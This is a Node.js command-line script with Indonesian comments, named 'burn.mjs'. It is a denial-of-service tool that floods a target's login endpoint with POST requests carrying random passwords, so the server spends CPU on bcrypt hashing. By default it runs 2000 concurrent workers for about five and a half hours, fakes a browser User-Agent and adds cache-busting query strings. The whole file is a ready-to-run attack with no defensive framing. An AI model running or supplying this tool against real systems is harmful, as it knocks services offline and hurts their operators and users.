#!/usr/bin/env node
// POST flood: bakar CPU bcrypt target (login selalu hash, walau user gak ada)
// usage: node burn.mjs <url> <json-template-dengan-%p> [-c conc] [-z dur]
// %p di body = password random per request
import https from 'node:https';
import http from 'node:http';
import { URL } from 'node:url';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
let url = args[0];
let tpl = args[1] || '{"username":"admin","password":"%p"}';
let conc = 2000;
let dur = 19800;

for (let i = 2; i < args.length; i++) {
  if (args[i] === '-c') conc = parseInt(args[++i], 10);
  else if (args[i] === '-z') dur = parseInt(args[++i], 10);
}

const target = new URL(url);
const mod = target.protocol === 'http:' ? http : https;
const t0 = Date.now();
const deadline = t0 + dur * 1000;

let ok = 0, err = 0;

setInterval(() => {
  const s = (Date.now() - t0) / 1000;
  console.log(`[${s.toFixed(0).padStart(5)}s] total=${ok + err} rps=${(ok / s).toFixed(0)} ok=${ok} err=${err}`);
}, 5000).unref();

const agentCount = Math.max(4, Math.ceil(conc / 100));
const mkAgent = () => new mod.Agent({ keepAlive: false, maxSockets: Math.ceil(conc / agentCount) + 8, timeout: 60000 });
const agents = Array.from({ length: agentCount }, mkAgent);

function one(agent) {
  return new Promise((resolve) => {
    const pw = crypto.randomBytes(12).toString('base64url');
    const body = tpl.replace(/%p/g, pw);
    const u = new URL(target);
    u.search = '?x=' + Date.now().toString(36);
    const req = mod.request(u, {
      method: 'POST',
      agent,
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(body),
        Connection: 'close',
      },
    }, (res) => {
      res.on('data', () => {});
      res.on('end', () => { ok++; resolve(); });
      res.on('error', () => { ok++; resolve(); });
    });
    req.on('error', () => { err++; resolve(); });
    req.write(body);
    req.end();
  });
}

async function worker(id) {
  while (Date.now() < deadline) {
    await one(agents[id % agents.length]);
  }
}

console.log(`burn ${url} conc=${conc} dur=${dur}s`);
const workers = [];
for (let i = 0; i < conc; i++) workers.push(worker(i));
await Promise.allSettled(workers);
console.log(`done: ok=${ok} err=${err}`);